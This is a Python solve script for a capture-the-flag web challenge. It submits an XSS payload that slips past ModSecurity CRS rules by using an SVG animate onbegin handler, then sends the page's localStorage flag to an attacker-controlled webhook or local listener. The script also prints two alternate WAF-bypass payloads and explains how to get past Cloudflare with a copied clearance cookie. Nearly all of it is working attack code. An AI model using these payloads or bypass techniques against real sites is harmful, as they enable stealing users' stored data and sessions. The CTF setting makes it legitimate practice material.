#!/usr/bin/env python3
"""
DuckWiki CTF Solve Script

WAF bypass: SVG <animate onbegin=...>
  - `onbegin` is NOT in CRS 941110 event-handler blocklist
  - `<svg>` is NOT in CRS 941160 blocked-tag list
  => anomaly score = 0, request passes through ModSecurity CRS PL1

Usage:
  # Local (docker-compose running on your machine):
  python solve.py

  # Remote CTF server with webhook.site:
  python solve.py --remote https://BOT_URL https://webhook.site/YOUR-UUID
"""

import argparse
import http.server
import socketserver
import sys
import threading
import time
import requests
from urllib.parse import parse_qs, unquote, urlparse

# ─── Argument parsing ─────────────────────────────────────────────────────────

parser = argparse.ArgumentParser()
parser.add_argument("--remote", nargs=2, metavar=("BOT_URL", "WEBHOOK_URL"),
                    help="Remote mode: <bot submit URL> <HTTPS webhook to receive flag>")
parser.add_argument("--cf-clearance", metavar="VALUE",
                    help="Value of cf_clearance cookie from browser (for Cloudflare bypass)")
parser.add_argument("--ua", metavar="USER_AGENT",
                    help="Browser User-Agent (must match the one used to solve Cloudflare)")
args = parser.parse_args()

# ─── Mode selection ───────────────────────────────────────────────────────────

if args.remote:
    # ── Remote mode ──────────────────────────────────────────────────────────
    BOT_URL     = args.remote[0].rstrip("/")
    EXFIL_URL   = args.remote[1].rstrip("/")
    LOCAL_MODE  = False

    print("[*] Mode: REMOTE")
    print(f"[*] Bot URL  : {BOT_URL}")
    print(f"[*] Exfil URL: {EXFIL_URL}")
    print()
    print("    Open your webhook dashboard to see incoming requests.")
    print("    Flag will appear in the `f` query parameter.\n")

else:
    # ── Local mode (docker-compose on localhost) ──────────────────────────────
    BOT_URL     = "http://localhost:9001"
    LISTEN_HOST = "0.0.0.0"
    LISTEN_PORT = 8888
    # Chromium inside Docker reaches host via host.docker.internal (Windows/Mac).
    # On Linux Docker use the bridge gateway IP, e.g. 172.17.0.1
    EXFIL_HOST  = "host.docker.internal"
    EXFIL_URL   = f"http://{EXFIL_HOST}:{LISTEN_PORT}"
    LOCAL_MODE  = True
    WAIT_TIMEOUT = 40

    print("[*] Mode: LOCAL (docker-compose)")
    print(f"[*] Bot URL  : {BOT_URL}")
    print(f"[*] Exfil URL: {EXFIL_URL}\n")

# ─── Local exfil server (local mode only) ────────────────────────────────────

flag_event = threading.Event()
captured   = []

if LOCAL_MODE:
    class FlagHandler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header("Access-Control-Allow-Origin", "*")
            self.end_headers()
            self.wfile.write(b"OK")
            qs   = parse_qs(urlparse(self.path).query)
            f    = qs.get("f", [""])[0]
            if f:
                flag = unquote(f)
                print(f"\n[+] FLAG: {flag}\n")
                captured.append(flag)
                flag_event.set()
            else:
                print(f"[*] Ping: {self.path}")

        def do_OPTIONS(self):
            self.send_response(200)
            self.send_header("Access-Control-Allow-Origin", "*")
            self.end_headers()

        def log_message(self, *_):
            pass

    srv = socketserver.TCPServer((LISTEN_HOST, LISTEN_PORT), FlagHandler)
    srv.allow_reuse_address = True
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    print(f"[*] Local exfil server listening on :{LISTEN_PORT}")

# ─── XSS payload ─────────────────────────────────────────────────────────────
#
# SVG animate `onbegin` fires immediately (begin="0s") when the page renders.
# No user interaction required. Works in headless Chromium.
#
# Image().src exfiltration:
#   - No CORS preflight (simple GET request)
#   - Server receives the request even if browser blocks reading the response
#   - For remote/HTTPS target: make sure EXFIL_URL is HTTPS too (Mixed Content)

payload = (
    "<svg xmlns='http://www.w3.org/2000/svg'><rect>"
    "<animate attributeName='x' from='0' to='1' dur='1s' begin='0s'"
    f" onbegin=\"new Image().src='{EXFIL_URL}/?f='+encodeURIComponent(localStorage.getItem('FLAG'))\"/>"
    "</rect></svg>"
)

print(f"[*] Payload: {payload}\n")
print(f"[*] Submitting to {BOT_URL} ...")

# ─── Submit ───────────────────────────────────────────────────────────────────

# Build headers/cookies for Cloudflare bypass (remote mode)
req_headers = {}
req_cookies = {}
if LOCAL_MODE is False:
    ua = args.ua or (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
        "AppleWebKit/537.36 (KHTML, like Gecko) "
        "Chrome/137.0.0.0 Safari/537.36"
    )
    req_headers["User-Agent"] = ua
    if args.cf_clearance:
        req_cookies["cf_clearance"] = args.cf_clearance
        print(f"[*] Using cf_clearance cookie\n")
    else:
        print("[!] No --cf-clearance provided.")
        print("    If Cloudflare blocks this, open the browser, solve the challenge,")
        print("    then copy the cf_clearance cookie value (F12 > Application > Cookies)")
        print("    and rerun with:  --cf-clearance <VALUE>  --ua '<your browser UA>'\n")

try:
    r = requests.post(BOT_URL + "/", data={"html": payload},
                      headers=req_headers, cookies=req_cookies, timeout=30)
except requests.RequestException as e:
    print(f"[-] Request failed: {e}")
    sys.exit(1)

print(f"[*] HTTP {r.status_code}  |  {r.text[:200]}")

if r.status_code == 403:
    print("\n[-] WAF blocked the payload. Try alternatives:\n")
    print("  [Alt 1] ontoggle — works if not in your CRS version:")
    alt1 = f"<details open ontoggle=\"new Image().src='{EXFIL_URL}/?f='+encodeURIComponent(localStorage.getItem('FLAG'))\"><summary>x</summary></details>"
    print(f"  {alt1}\n")
    print("  [Alt 2] CSS animation onanimationstart:")
    alt2 = f"<div style='animation:x .1s' onanimationstart=\"new Image().src='{EXFIL_URL}/?f='+encodeURIComponent(localStorage.getItem('FLAG'))\">x<style>@keyframes x{{from{{color:red}}to{{color:blue}}}}</style></div>"
    print(f"  {alt2}\n")
    sys.exit(1)

if r.status_code != 200:
    print(f"[-] Unexpected status: {r.status_code}")
    sys.exit(1)

# ─── Wait (local mode) ────────────────────────────────────────────────────────

if LOCAL_MODE:
    print(f"\n[*] Bot accepted. Waiting up to {WAIT_TIMEOUT}s for callback …")
    if flag_event.wait(timeout=WAIT_TIMEOUT):
        print(f"[+] Done! Flag: {captured[0]}")
    else:
        print("[-] Timeout — no callback received.")
        print(f"    Verify the bot container can reach {EXFIL_HOST}:{LISTEN_PORT}")
        print("    On Linux Docker try EXFIL_HOST = '172.17.0.1' (bridge IP)")
    srv.shutdown()
else:
    print("\n[*] Page created. Check your webhook dashboard for the flag.")
    print("    It arrives as: GET /?f=<url-encoded-flag>")
